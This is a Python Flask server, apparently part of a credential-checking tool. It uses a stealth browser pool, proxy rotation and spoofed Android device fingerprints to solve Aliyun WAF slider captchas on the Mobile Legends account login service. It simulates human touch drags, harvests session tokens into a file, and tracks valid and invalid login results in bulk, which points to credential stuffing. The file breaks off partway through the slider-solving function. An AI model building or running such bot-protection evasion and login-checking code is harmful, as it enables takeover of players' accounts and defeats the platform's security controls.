# -*- coding: utf-8 -*-
# author: Tyraaah
"""
hostserver.py — WAF Solver (browser-backed warm-page pool) + login proxy

Fixes R1_BLOCKED and the FETCH_ERR:timeout storm by:
  - per-attempt AbortController (no shared abort across re-fires)
  - post-solve polling of the SAME promise (Aliyun SDK auto-resubmits)
  - only re-fire when the promise is genuinely dead
  - acw_tc + acw_sc__v2 both captured after the fetch fully resolves

Kept:
  - cycle reset every WAF_CYCLE_EVERY solves
  - timeout watchdog + dead-batch watchdog
  - pending_logins queue, kill_gen, monitor page, Cloudflare tunnel
"""
import hashlib, json, sys, time, random, string, threading, uuid, os, re, tempfile, shutil, subprocess, gzip, queue, math, asyncio
from collections import deque as _deque
from flask import Flask, Response, request, jsonify
from urllib.parse import quote as _url_quote
from datetime import datetime
# Windows consoles default to cp437/cp1252. Force UTF-8 and never raise on an
# unencodable character inside a Flask view (that turns into a 500).
for _stream in (sys.stdout, sys.stderr):
    try:
        _stream.reconfigure(encoding='utf-8', errors='backslashreplace')
    except Exception:
        pass

try:
    from curl_cffi.requests import Session
except ImportError:
    print("[!] pip install curl_cffi flask"); sys.exit(1)

try:
    from cloakbrowser import launch_async
    _HAS_BROWSER = True
except ImportError:
    _HAS_BROWSER = False
    print("[!] cloakbrowser not installed — /api/waf and /api/login will return 502 until you `pip install cloakbrowser`", flush=True)

app = Flask(__name__)

LOGIN_URL  = 'https://accountmtapi.mobilelegends.com'
LOGIN_PAGE = 'https://mtacc.mobilelegends.com/v3.0/inapp/loginbyemail'
MONITOR_KEY = 'ABCD1234'
HERE = os.path.dirname(os.path.abspath(__file__))
PORT = int(os.getenv("HOST_PORT") or os.getenv("WAF_PORT") or "5555")

# * cycle config *
CYCLE_EVERY = int(os.getenv("WAF_CYCLE_EVERY", "100"))
# Full browser/session recycle after N login attempts (poisoned WAF pages after long run)
SESSION_RESET_EVERY = int(os.getenv("SESSION_RESET_EVERY", "100"))
# Consecutive slider failures before force recycle warm pool
SLIDER_FAIL_RESET = int(os.getenv("SLIDER_FAIL_RESET", "8"))
# Consecutive WAF/R1_BLOCKED before force session recycle
WAF_HIT_RESET = int(os.getenv("WAF_HIT_RESET", "5"))
_waf_hit_streak = 0
_cycle_count = 0
_cycle_lock = threading.Lock()
_session_login_count = 0
_slider_fail_streak = 0
_session_stats_lock = threading.Lock()
_recycle_lock = threading.Lock()
_recycle_pending = False

# * staging slider distance override (test-mode only) *
# When WAF_STAGING_SLIDER_DIST is set to a positive integer (e.g. 290) in a
# staging/authorised environment, it replaces the 280 px hard-coded fallback
# that is used ONLY when the live DOM measurement (box["mt"]) is unavailable.
# The live DOM measurement always takes precedence; this value is never used
# during a normal run where the page returns a valid mt value.  Set to 0
# (default) to keep the original 280 px fallback and normal behaviour.
STAGING_SLIDER_DIST = int(os.getenv("WAF_STAGING_SLIDER_DIST", "0"))

def _bump_cycle():
    global _cycle_count
    with _cycle_lock:
        _cycle_count += 1
        return _cycle_count, (_cycle_count % CYCLE_EVERY == 0)

def _reset_cycle():
    global _cycle_count
    with _cycle_lock:
        old = _cycle_count
        _cycle_count = 0
        return old


def _note_slider_result(ok):
    """Track slider success/fail; schedule warm recycle on streak."""
    global _slider_fail_streak
    with _session_stats_lock:
        if ok:
            _slider_fail_streak = 0
            return
        _slider_fail_streak += 1
        streak = _slider_fail_streak
    if streak >= SLIDER_FAIL_RESET:
        print(f"  \033[93m* SLIDER FAIL STREAK {streak} >= {SLIDER_FAIL_RESET} * recycle warm pool\033[0m", flush=True)
        _schedule_warm_recycle(f"slider_fail_streak_{streak}")
        with _session_stats_lock:
            _slider_fail_streak = 0


def _note_waf_hit(is_waf):
    """Consecutive WAF / R1_BLOCKED / HTML interstitial → full session reset.

    Residential proxy still hits WAF when warm pages/cookies are poisoned
    after a long run. Recycle browser contexts + bump kill_gen.
    """
    global _waf_hit_streak
    with _session_stats_lock:
        if not is_waf:
            _waf_hit_streak = 0
            return
        _waf_hit_streak += 1
        streak = _waf_hit_streak
    print(f"  \033[93m* WAF HIT streak={streak}/{WAF_HIT_RESET}\033[0m", flush=True)
    if streak >= WAF_HIT_RESET:
        print(f"  \033[91m* WAF STREAK {streak} >= {WAF_HIT_RESET} * SESSION RESET\033[0m", flush=True)
        with _session_stats_lock:
            _waf_hit_streak = 0
        try:
            _watchdog_reset()
        except Exception as e:
            print(f"  [waf] watchdog err {e}", flush=True)
        try:
            _schedule_warm_recycle(f"waf_hit_streak_{streak}")
        except Exception as e:
            print(f"  [waf] recycle err {e}", flush=True)


def _note_login_attempt():
    """Every SESSION_RESET_EVERY logins → full session recycle (fresh WAF pages)."""
    global _session_login_count
    with _session_stats_lock:
        _session_login_count += 1
        n = _session_login_count
    if n > 0 and n % SESSION_RESET_EVERY == 0:
        print(f"  \033[93m* SESSION RESET every {SESSION_RESET_EVERY} checks (n={n}) *\033[0m", flush=True)
        _schedule_warm_recycle(f"session_every_{SESSION_RESET_EVERY}_n={n}")
        try:
            _watchdog_reset()
        except Exception:
            pass


def _schedule_warm_recycle(reason=""):
    """Fire async warm-pool rebuild on the browser event loop (non-blocking)."""
    global _recycle_pending
    with _recycle_lock:
        if _recycle_pending:
            return
        _recycle_pending = True
    def _run():
        global _recycle_pending
        try:
            loop = _waf_loop
            if loop is None:
                return
            fut = asyncio.run_coroutine_threadsafe(_recycle_warm_pool(reason), loop)
            try:
                fut.result(timeout=90)
            except Exception as e:
                print(f"  \033[91m* recycle wait err: {e}\033[0m", flush=True)
        finally:
            with _recycle_lock:
                _recycle_pending = False
    threading.Thread(target=_run, daemon=True, name="warm-recycle").start()


async def _recycle_warm_pool(reason=""):
    """Close all warm contexts and rebuild. Stops poisoned slider state after long runs."""
    global _warm_queue, _warm_init
    print(f"  \033[93m* RECYCLE WARM POOL reason={reason}\033[0m", flush=True)
    old_q = _warm_queue
    _warm_queue = asyncio.Queue()
    _warm_init = asyncio.Event()
    closed = 0
    if old_q is not None:
        while True:
            try:
                item = old_q.get_nowait()
            except Exception:
                break
            try:
                ctx = item[0] if isinstance(item, (tuple, list)) else None
                if ctx is not None:
                    await ctx.close()
                    closed += 1
            except Exception:
                pass
    try:
        browser = await _get_waf_browser()
        for wid in range(WARM_SIZE):
            try:
                item = await _make_warm_page(browser, wid)
                _warm_queue.put_nowait(item)
            except Exception as e:
                print(f"  \033[91m* recycle prime err w{wid}: {e}\033[0m", flush=True)
        _warm_init.set()
        print(f"  \033[92m* Warm pool rebuilt ({WARM_SIZE} pages, closed={closed})\033[0m", flush=True)
    except Exception as e:
        print(f"  \033[91m* recycle failed: {e}\033[0m", flush=True)
        try:
            _warm_init.set()
        except Exception:
            pass

# * token save *
TOKEN_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'tokens.txt')
_token_file_lock = threading.Lock()

_token_save_queue = queue.Queue()

def _token_save_worker():
    """Background thread: drain token save queue to avoid blocking Flask handlers."""
    while True:
        try:
            token_data = _token_save_queue.get()
        except Exception:
            continue
        try:
            atoken = token_data.get('u_atoken', '')
            asig = token_data.get('u_asig', '')
            if not asig:
                continue
            url = f"{LOGIN_URL}/?u_atoken={atoken}&u_asig={asig}"
            with _token_file_lock:
                with open(TOKEN_FILE, 'a', encoding='utf-8') as f:
                    f.write(url + '\n')
            _register_token_url(asig, url)
        except Exception as e:
            print(f"  \033[91m* Token save failed: {e}\033[0m", flush=True)
        finally:
            try:
                _token_save_queue.task_done()
            except Exception:
                pass

threading.Thread(target=_token_save_worker, daemon=True, name="token-save").start()

def _save_token_url(token_data):
    """Enqueue token save – never blocks the Flask request thread."""
    try:
        if token_data.get('u_asig'):
            _token_save_queue.put_nowait(token_data)
    except queue.Full:
        pass  # drop under extreme backpressure

# * proxies *
PROXIES = []

def _load_proxies(path):
    global PROXIES
    try:
        with open(path, 'r') as f:
            raw = [line.strip() for line in f if line.strip()]
        seen = set()
        for p in raw:
            if p not in seen:
                seen.add(p)
                PROXIES.append(f"http://{p}")
        print(f"  \033[93m* Loaded {len(PROXIES)} unique proxies from {path}\033[0m", flush=True)
    except FileNotFoundError:
        print(f"  \033[91m* Proxy file not found: {path}\033[0m", flush=True)

def _get_proxy():
    if not PROXIES:
        return None
    p = random.choice(PROXIES)
    return {'http': p, 'https': p}

def _normalize_user_proxy(raw):
    """Accept common proxy formats → curl_cffi dict + playwright dict.
    Formats: user:pass@host:port | host:port:user:pass | host:port | http://...
    """
    if not raw:
        return None, None, None
    s = str(raw).strip()
    if not s:
        return None, None, None
    # strip scheme
    s2 = s
    for pref in ('http://', 'https://', 'socks5://', 'socks4://'):
        if s2.lower().startswith(pref):
            s2 = s2[len(pref):]
            break
    host = port = user = pwd = None
    if '@' in s2:
        auth, hp = s2.rsplit('@', 1)
        if ':' in auth:
            user, pwd = auth.split(':', 1)
        else:
            user, pwd = auth, ''
        if ':' in hp:
            host, port = hp.rsplit(':', 1)
        else:
            host, port = hp, '80'
    else:
        parts = s2.split(':')
        if len(parts) == 2:
            host, port = parts[0], parts[1]
        elif len(parts) >= 4:
            host, port, user, pwd = parts[0], parts[1], parts[2], ':'.join(parts[3:])
        elif len(parts) == 3:
            host, port, user = parts[0], parts[1], parts[2]
            pwd = ''
        else:
            return None, None, None
    try:
        int(port)
    except Exception:
        return None, None, None
    if not host:
        return None, None, None
    from urllib.parse import quote as _q
    if user is not None:
        # encode special chars in user/pass so CONNECT auth works
        url = f"http://{_q(user, safe='')}:{_q(pwd or '', safe='')}@{host}:{port}"
    else:
        url = f"http://{host}:{port}"
    curl_dict = {'http': url, 'https': url}
    pw_dict = {'server': f'http://{host}:{port}'}
    if user is not None:
        pw_dict['username'] = user
        pw_dict['password'] = pwd or ''
    return curl_dict, pw_dict, f"{host}:{port}"


# * devices *
DEVICES = [
    {'model':'SM-A055F','build':'AP3A.240905.015.A2','ver':'15','imp':'chrome','cv':'131.0.6778.200','brand':'"Chromium";v="131","Not_A Brand";v="24"'},
    {'model':'SM-A155F','build':'UP1A.231005.007',   'ver':'14','imp':'chrome','cv':'128.0.6613.146','brand':'"Chromium";v="128","Not;A=Brand";v="24"'},
    {'model':'SM-G990B','build':'UP1A.231005.007',   'ver':'14','imp':'chrome','cv':'126.0.6478.188','brand':'"Chromium";v="126","Not/A)Brand";v="8"'},
    {'model':'Pixel 7', 'build':'AP2A.240905.003',   'ver':'14','imp':'chrome','cv':'130.0.6723.116','brand':'"Chromium";v="130","Not?A_Brand";v="99"'},
    {'model':'Pixel 8', 'build':'AP3A.241005.015',   'ver':'15','imp':'chrome','cv':'131.0.6778.135','brand':'"Chromium";v="131","Not_A Brand";v="24"'},
    {'model':'Redmi Note 12','build':'TP1A.220624.014','ver':'13','imp':'chrome','cv':'124.0.6367.179','brand':'"Chromium";v="124","Not-A.Brand";v="99"'},
    {'model':'Redmi Note 13','build':'UKQ1.231108.001','ver':'14','imp':'chrome','cv':'129.0.6668.100','brand':'"Chromium";v="129","Not=A?Brand";v="8"'},
    {'model':'POCO X5',  'build':'UKQ1.230917.001',  'ver':'14','imp':'chrome','cv':'127.0.6533.103','brand':'"Chromium";v="127","Not)A;Brand";v="99"'},
    {'model':'POCO F5',  'build':'UKQ1.230917.001',  'ver':'14','imp':'chrome','cv':'125.0.6422.165','brand':'"Chromium";v="125","Not.A/Brand";v="24"'},
    {'model':'vivo Y36', 'build':'TP1A.220624.014',  'ver':'13','imp':'chrome','cv':'123.0.6312.118','brand':'"Chromium";v="123","Not:A-Brand";v="8"'},
    {'model':'vivo V29', 'build':'UP1A.231005.007',  'ver':'14','imp':'chrome','cv':'130.0.6723.86', 'brand':'"Chromium";v="130","Not?A_Brand";v="99"'},
    {'model':'OPPO A78', 'build':'TP1A.220624.014',  'ver':'13','imp':'chrome','cv':'126.0.6478.122','brand':'"Chromium";v="126","Not/A)Brand";v="8"'},
    {'model':'realme 11','build':'UKQ1.231108.001',  'ver':'14','imp':'chrome','cv':'128.0.6613.88', 'brand':'"Chromium";v="128","Not;A=Brand";v="24"'},
    {'model':'Samsung Galaxy A54','build':'UP1A.231005.007','ver':'14','imp':'chrome','cv':'129.0.6668.70','brand':'"Chromium";v="129","Not=A?Brand";v="8"'},
    {'model':'Infinix Note 30','build':'TP1A.220624.014','ver':'13','imp':'chrome','cv':'124.0.6367.113','brand':'"Chromium";v="124","Not-A.Brand";v="99"'},
    {'model':'Tecno Spark 10','build':'TP1A.220624.014','ver':'12','imp':'chrome','cv':'122.0.6261.119','brand':'"Chromium";v="122","Not(A:Brand";v="24"'},
]

def _make_ua(dev):
    return (f"Mozilla/5.0 (Linux; Android {dev['ver']}; {dev['model']} "
            f"Build/{dev['build']}; wv) AppleWebKit/537.36 (KHTML, like Gecko) "
            f"Version/4.0 Chrome/{dev['cv']} Mobile Safari/537.36;UniWebView;mtakit")

def _make_sec_headers(dev):
    return {
        'Sec-Ch-Ua':          f'{dev["brand"]}',
        'Sec-Ch-Ua-Mobile':   '?1',
        'Sec-Ch-Ua-Platform': '"Android"',
        'Sec-Ch-Ua-Full-Version': dev['cv'],
        'Sec-Ch-Ua-Model':    f'"{dev["model"]}"',
        'Sec-Ch-Ua-Platform-Version': f'"{dev["ver"]}.0.0"',
    }

# * session store *
waf_sessions = {}
waf_sessions_lock = threading.Lock()

def _store_session(sid, dev, proxy, ua, sess):
    with waf_sessions_lock:
        waf_sessions[sid] = {'dev': dev, 'proxy': proxy, 'ua': ua, 'sess': sess, 'ts': time.time()}
        # Only scan for expired entries when pool is large (avoid O(n) on every call)
        if len(waf_sessions) > 32:
            now = time.time()
            expired = [k for k, v in waf_sessions.items() if now - v['ts'] > 300]
            for k in expired:
                del waf_sessions[k]

# * state *
TOKEN_EXPIRY = 120
lock        = threading.Lock()
token_pool  = _deque()  # O(1) popleft vs O(n) list.pop(0)
used_sigs   = set()
known_sigs  = set()
total_ok    = 0
total_fail  = 0
total_valid   = 0
total_invalid = 0
t_start     = time.time()
logs        = _deque(maxlen=200)  # thread-safe bounded, no lock needed for append  # thread-safe bounded, no lock needed for append

consumer_stats = {}
consumer_lock  = threading.Lock()

# --- consecutive-timeout watchdog -----------------------------------------
TIMEOUT_WATCHDOG = int(os.getenv("WAF_TIMEOUT_WATCHDOG", "6"))

# --- dead-batch watchdog ---------------------------------------------------
DEAD_BATCH_THRESHOLD = int(os.getenv("WAF_DEAD_BATCH", "40"))
DEAD_BATCH_WINDOW = float(os.getenv("WAF_DEAD_BATCH_WINDOW", "180"))
WATCHDOG_COOLDOWN = float(os.getenv("WAF_WATCHDOG_COOLDOWN", "30"))
_consecutive_timeouts = 0
_timeout_lock = threading.Lock()
_last_watchdog_reset = 0.0
_dead_streak = 0
_dead_ok_since_reset = 0
_dead_first_ts = 0.0
_dead_lock = threading.Lock()

_kill_gen = 0
_kill_gen_lock = threading.Lock()

def _bump_kill_gen():
    global _kill_gen
    with _kill_gen_lock:
        _kill_gen += 1
        return _kill_gen

def _current_kill_gen():
    with _kill_gen_lock:
        return _kill_gen


def _watchdog_reset():
    """Server-side recovery equivalent to pressing Kill & Reset."""
    _bump_kill_gen()
    _reset_cycle()
    with pending_logins_lock:
        dropped = len(pending_logins)
        # Preserve session IDs referenced by in-flight 'solving' entries
        # so that /api/token can still complete the POST after the reset.
        _solving_sids = {e.get('id') for e in pending_logins.values()
                         if e.get('status') == 'solving'}
        pending_logins.clear()  # dict clear – O(1)
    with waf_sessions_lock:
        # Keep sessions that belong to in-flight solves; drop the rest
        if _solving_sids:
            for k in [k for k in waf_sessions if k not in _solving_sids]:
                del waf_sessions[k]
        else:
            waf_sessions.clear()
    drained = 0
    while not _PREFETCH_QUEUE.empty():
        try:
            _PREFETCH_QUEUE.get_nowait()
            drained += 1
        except Exception:
            break
    print(f"  \033[93m* WATCHDOG RESET * dropped={dropped} drained={drained}\033[0m", flush=True)
    try:
        _log(f"watchdog reset: dropped={dropped} drained={drained}")
    except Exception:
        pass


def _record_timeout():
    global _consecutive_timeouts, _last_watchdog_reset
    with _timeout_lock:
        _consecutive_timeouts += 1
        streak = _consecutive_timeouts
        now = time.time()
        if streak < TIMEOUT_WATCHDOG:
            return False
        if now - _last_watchdog_reset < WATCHDOG_COOLDOWN:
            return False
        _last_watchdog_reset = now
        _consecutive_timeouts = 0
    print(f"  \033[93m* WATCHDOG: {streak} consecutive timeouts * reset, continuing\033[0m", flush=True)
    _watchdog_reset()
    return True


def _record_alive():
    global _consecutive_timeouts
    with _timeout_lock:
        _consecutive_timeouts = 0


def record_login_verdict(kind):
    """kind: "valid" | "invalid" | "error". Detects a poisoned batch."""
    global _dead_streak, _dead_ok_since_reset, _dead_first_ts
    now = time.time()
    with _dead_lock:
        if kind == "valid":
            _dead_ok_since_reset += 1
            _dead_streak = 0
            _dead_first_ts = 0.0
            return False
        if kind != "invalid":
            return False
        _dead_streak += 1
        if _dead_first_ts == 0.0:
            _dead_first_ts = now
        streak = _dead_streak
        ok = _dead_ok_since_reset
        span = now - _dead_first_ts
    if ok > 0:
        return False
    if streak < DEAD_BATCH_THRESHOLD:
        return False
    if span > DEAD_BATCH_WINDOW:
        return False
    with _dead_lock:
        if _dead_ok_since_reset > 0:
            return False
        _dead_streak = 0
        _dead_first_ts = 0.0
    print(f"  \033[91m* DEAD BATCH: {streak} INVALID in {span:.0f}s with 0 VALID "
          f"* resetting (was kill & reset by hand)\033[0m", flush=True)
    try:
        _log(f"dead batch detected: {streak} invalid / {span:.0f}s", False)
    except Exception:
        pass
    _watchdog_reset()
    return True



# * pending login queue *
# pending_logins: id -> entry dict (OrderedDict preserves insertion order)
pending_logins = {}  # type: dict[str, dict]
pending_logins_lock = threading.RLock()  # RLock: some paths re-enter while holding it

def _track_consumer(ip):
    with consumer_lock:
        if ip not in consumer_stats:
            consumer_stats[ip] = {'count': 0, 'first': time.time(), 'last': 0}
        consumer_stats[ip]['count'] += 1
        consumer_stats[ip]['last'] = time.time()

_token_url_map      = {}
_token_url_map_lock = threading.Lock()

def _register_token_url(asig, url_line):
    with _token_url_map_lock:
        _token_url_map[asig] = url_line

def _cleanup_expired_tokens():
    while True:
        try:
            time.sleep(10)
            now = time.time()
            expired_sigs = set()
            # Acquire main lock once to get both active_sigs and used_sigs snapshot
            with lock:
                active_sigs = {t.get('u_asig', '') for t in token_pool}
                _used_snap = set(used_sigs)
            with _token_url_map_lock:
                sigs_to_check = list(_token_url_map.keys())
            for sig in sigs_to_check:
                if sig in _used_snap or sig not in active_sigs:
                    expired_sigs.add(sig)
            if not expired_sigs:
                continue
            with _token_file_lock:
                if not os.path.exists(TOKEN_FILE):
                    continue
                with open(TOKEN_FILE, 'r', encoding='utf-8') as f:
                    lines = f.readlines()
                new_lines = []
                removed = 0
                for line in lines:
                    line_stripped = line.strip()
                    if not line_stripped:
                        continue
                    m = re.search(r'u_asig=([^&\s]+)', line_stripped)
                    if m and m.group(1) in expired_sigs:
                        removed += 1
                        continue
                    new_lines.append(line)
                if removed > 0:
                    with open(TOKEN_FILE, 'w', encoding='utf-8') as f:
                        f.writelines(new_lines)
                    _log(f"* Cleaned {removed} expired tokens from file", True)
            with _token_url_map_lock:
                for sig in expired_sigs:
                    _token_url_map.pop(sig, None)
        except Exception as e:
            print(f"  \033[91m* Token cleanup error: {e}\033[0m", flush=True)

threading.Thread(target=_cleanup_expired_tokens, daemon=True).start()

def _log(msg, ok=True):
    # deque(maxlen=200) is bounded – append never grows beyond 200, no slice needed
    logs.append({'ts': datetime.now().strftime('%H:%M:%S'), 'msg': msg, 'ok': ok})

# ══════════════════════════════════════════════════════════════════════════
#  BROWSER + WARM-PAGE POOL
# ══════════════════════════════════════════════════════════════════════════
WAF_FETCH_URL       = 'https://accountmtapi.mobilelegends.com/'
WARM_SIZE           = int(os.environ.get('WAF_WARM_PAGES', '4'))
WARM_REBUILD_USE    = int(os.environ.get('WAF_WARM_REBUILD', '8'))
POLL_INTERVAL_S     = float(os.environ.get('WAF_POLL_INTERVAL', '0.08'))
WAF_FETCH_TIMEOUT_S = int(os.environ.get('WAF_SOLVE_TIMEOUT', '45'))
FETCH_TIMEOUT_MS    = int(os.environ.get('WAF_FETCH_TIMEOUT_MS', '30000'))
_DEBUG = os.environ.get('WAF_DEBUG', '1') != '0'
def dbg(m):
    if _DEBUG: print(f"  DBG {m}", flush=True)

_waf_browser      = None
_waf_browser_lock = threading.Lock()
_waf_loop         = None
_waf_loop_ready   = threading.Event()

_warm_queue   = None
_warm_init    = None
_warm_browser = None

def _ensure_waf_loop():
    global _waf_loop
    with _waf_browser_lock:
        if _waf_loop is not None:
            return _waf_loop
        _waf_loop = asyncio.new_event_loop()
        def _run():
            asyncio.set_event_loop(_waf_loop)
            _waf_loop_ready.set()
            _waf_loop.run_forever()
        threading.Thread(target=_run, daemon=True, name="waf-loop").start()
        _waf_loop_ready.wait(timeout=5)
        return _waf_loop

async def _get_waf_browser():
    global _waf_browser
    if _waf_browser is None:
        _waf_browser = await launch_async(headless=False, humanize=True)
    return _waf_browser

async def _make_warm_page(browser, wid=0):
    ctx = await browser.new_context(has_touch=True)
    page = await ctx.new_page()
    page.set_default_timeout(25000)
    try:
        await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=30000)
    except Exception as e:
        dbg(f"w{wid} goto failed: {str(e)[:120]}")
    try:
        await page.wait_for_selector("#aliyunCaptcha-sliding-slider", timeout=4000)
        dbg(f"w{wid} WAF slider appeared on load")
        # Solve it immediately so the page is clean before it enters the pool
        ok, reason = await _solve_waf_in_page(page, ctx, wid)
        dbg(f"w{wid} pre-solve on make: {reason}")
        if ok:
            # Let cookies settle after solve
            await asyncio.sleep(0.5)
    except Exception:
        pass
    # Wait until no interstitial HTML is present before declaring page ready.
    # This prevents the warm pool from handing out pages that still have WAF
    # JS running, which is the root cause of the non-JSON storm.
    for _ in range(20):
        try:
            has_waf = await page.evaluate(
                "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            if not has_waf:
                break
        except Exception:
            break
        await asyncio.sleep(0.3)
    dbg(f"w{wid} page ready")
    return (ctx, page, wid, 0)

async def _init_warm_pool():
    global _warm_queue, _warm_browser, _warm_init
    if _warm_queue is not None:
        return
    _warm_browser = await _get_waf_browser()
    _warm_queue = asyncio.Queue()
    _warm_init = asyncio.Event()
    async def _prime():
        for wid in range(WARM_SIZE):
            try:
                item = await _make_warm_page(_warm_browser, wid)
                _warm_queue.put_nowait(item)
            except Exception as e:
                print(f"  \033[91m* warm prime err w{wid}: {e}\033[0m", flush=True)
        _warm_init.set()
        print(f"  \033[92m* Warm pool ready ({WARM_SIZE} pages)\033[0m", flush=True)
    asyncio.ensure_future(_prime())

async def _acquire_warm():
    if _warm_queue is None:
        await _init_warm_pool()
    try:
        await asyncio.wait_for(_warm_init.wait(), timeout=30)
    except asyncio.TimeoutError:
        pass
    try:
        return await asyncio.wait_for(_warm_queue.get(), timeout=30)
    except asyncio.TimeoutError:
        browser = _warm_browser or await _get_waf_browser()
        return await _make_warm_page(browser, 0)

async def _rearm(ctx, page, wid, uses):
    try:
        if uses + 1 >= WARM_REBUILD_USE:
            try: await ctx.close()
            except Exception: pass
            browser = _warm_browser or await _get_waf_browser()
            _warm_queue.put_nowait(await _make_warm_page(browser, wid))
            return
        await page.goto("about:blank", wait_until="commit", timeout=8000)
        await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=20000)
        # Solve any slider that appeared immediately on load before returning
        # the page to the pool — prevents the interstitial-storm.
        try:
            has_slider = await page.evaluate(
                "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
            if has_slider:
                ok, reason = await _solve_waf_in_page(page, ctx, wid)
                dbg(f"w{wid} rearm pre-solve: {reason}")
                if ok:
                    await asyncio.sleep(0.5)
        except Exception:
            pass
        # Wait for interstitial to clear (up to 6s)
        for _ in range(20):
            try:
                still = await page.evaluate(
                    "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
                if not still:
                    break
            except Exception:
                break
            await asyncio.sleep(0.3)
        _warm_queue.put_nowait((ctx, page, wid, uses + 1))
    except Exception:
        try: await ctx.close()
        except Exception: pass
        try:
            browser = _warm_browser or await _get_waf_browser()
            _warm_queue.put_nowait(await _make_warm_page(browser, wid))
        except Exception:
            pass

def _spawn_rearm(ctx, page, wid, uses):
    asyncio.ensure_future(_rearm(ctx, page, wid, uses))

# ══════════════════════════════════════════════════════════════════════════
#  IN-PAGE FETCH + SLIDER SOLVER
# ══════════════════════════════════════════════════════════════════════════
FETCH_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/plain, */*",
    "X-Requested-With": "com.mobile.legends",
    "Referer": LOGIN_PAGE,
    "Origin": "https://mtacc.mobilelegends.com",
}

def _abortable_fetch_js(body, var_name="__loginPromise",
                        abort_var="__loginAbort", timeout_ms=None):
    """Build the in-page fetch bootstrap.

    The caller MUST pass a unique (var_name, abort_var) pair per attempt.
    Sharing them across attempts causes the 2nd attempt's fetch to be killed
    by the 1st attempt's already-fired AbortController — the source of the
    FETCH_ERR:timeout storm.
    """
    if timeout_ms is None:
        timeout_ms = FETCH_TIMEOUT_MS
    return (
        f"(()=>{{"
        f"try{{if(window.{abort_var})window.{abort_var}.abort();}}catch(e){{}}"
        f"const ctl=new AbortController();"
        f"window.{abort_var}=ctl;"
        f"const tm=setTimeout(()=>{{try{{ctl.abort();}}catch(e){{}}}},{timeout_ms});"
        f"window.{var_name}=fetch('{WAF_FETCH_URL}',{{method:'POST',credentials:'include',"
        f"headers:{json.dumps(FETCH_HEADERS)},body:{json.dumps(body)},signal:ctl.signal}})"
        f".then(r=>r.text())"
        f".catch(e=>'FETCH_ERR:'+((e&&e.name==='AbortError')?'timeout_abort':(e&&e.message||e)))"
        f".finally(()=>clearTimeout(tm));"
        f"}})();"
    )


def _abort_js(var_name, abort_var):
    """Abort + clear a specific attempt's fetch state."""
    return (f"()=>{{try{{if(window.{abort_var})window.{abort_var}.abort()}}"
            f"catch(e){{}};"
            f"try{{delete window.{var_name}}}catch(e){{}};"
            f"try{{delete window.{abort_var}}}catch(e){{}}}}")


async def _collect_cookies(ctx):
    cookies = {}
    try:
        for ck in await ctx.cookies():
            cookies[ck['name']] = ck['value']
    except Exception:
        pass
    return cookies

async def _dispatch(cdp, etype, x, y, keep=False):
    pts = [] if keep else [{"x": float(x), "y": float(y),
                            "radiusX": 6, "radiusY": 6, "force": 1, "id": 1}]
    try:
        await cdp.send("Input.dispatchTouchEvent",
                       {"type": etype, "touchPoints": pts})
    except Exception:
        pass

async def _human_drag(ctx, page, sx, sy, dist):
    try:
        cdp = await ctx.new_cdp_session(page)
        R = lambda a, b: a + random.random() * (b - a)
        pts = []
        x = 0.0
        acc_end = dist * R(0.28, 0.40)
        for i in range(2 + int(random.random() * 2)):
            x += R(3, 7) * (1 + i * 0.6)
            if x > acc_end:
                x = acc_end
                break
            pts.append({"x": x, "d": R(6, 12)})
        nf = 4 + int(random.random() * 3)
        rem = dist - x
        for i in range(nf):
            step = rem / (nf - i) * R(0.8, 1.2)
            if step < 4 or x + step >= dist - 1:
                break
            x += step
            pts.append({"x": x, "d": R(2, 5)})
        pts.append({"x": dist + R(1.5, 3), "d": R(6, 11)})
        pts.append({"x": dist + R(-1, 1),   "d": R(5, 9)})
        pts.append({"x": dist,              "d": R(3, 6)})
        await _dispatch(cdp, "touchStart", sx, sy)
        await asyncio.sleep(R(8, 15) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0
            wb = 2.6 * math.sin(math.pi * prog)
            dy = wb * 0.3 if p["x"] >= dist else wb * R(0.55, 1.0)
            await _dispatch(cdp, "touchMove", sx + p["x"], sy + dy + R(-0.4, 0.4))
            await asyncio.sleep(p["d"] / 1000)
        await _dispatch(cdp, "touchEnd", sx + dist, sy, keep=True)
        return True
    except Exception as e:
        print(f"  \033[91m* drag err: {e}\033[0m", flush=True)
        return False

async def _solve_waf_in_page(page, ctx, wid=0):
    try:
        present = await page.evaluate(
            "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')")
    except Exception:
        present = False
    if not present:
        return True, "no_slider"

    try:
        await page.wait_for_function(
            "()=>{const s=document.getElementById('aliyunCaptcha-sliding-slider');"
            "if(!s) return false;"
            "const r=s.getBoundingClientRect();"
            "return r.width>10 && r.height>10;}",
            timeout=5000)
    except Exception:
        return False, "slider_not_ready"

    box = await page.evaluate(r"""()=>{
        const s=document.getElementById('aliyunCaptcha-sliding-slider');
        if(!s) return null;
        const r=s.getBoundingClientRect();
        const w=s.closest('#aliyunCaptcha-sliding-wrapper')||s.parentElement;
        const pr=w?w.getBoundingClientRect():r;
        return {x:r.x,y:r.y,w:r.width,h:r.height,mt:pr.width-r.width};
    }""")
    if not box:
        return False, "no_box"

    try:
        pre_acw = {c["name"] for c in await ctx.cookies() if c["name"].startswith("acw")}
    except Exception:
        pre_acw = set()

    # Use the live DOM measurement (box["mt"]) when available.  Fall back to
    # STAGING_SLIDER_DIST (env WAF_STAGING_SLIDER_DIST) when it is set > 0,
    # otherwise keep the original 280 px default.
    _slider_fallback = float(STAGING_SLIDER_DIST) if STAGING_SLIDER_DIST > 0 else 280.0
    dist = min(290.0, max(40.0, box.get("mt", _slider_fallback)))
    verify_ok = {"value": False}

    async def on_response(response):
        url = response.url or ""
        if not any(k in url for k in ("verify","slideVerify","captcha","_____tmd_____")):
            return
        try:
            text = await response.text()
            dbg(f"verify resp: {response.status} {url[-70:]} body={text[:100]}")
            if ('"VerifyResult":true' in text
                or '"success":true' in text
                or '"Success":true' in text
                or '"Message":"success"' in text
                or '"message":"success"' in text
                or '"Code":0' in text
                or '"code":0' in text):
                verify_ok["value"] = True
        except Exception:
            pass
    page.on("response", on_response)

    sx = box["x"] + box["w"] / 2
    sy = box["y"] + box["h"] / 2
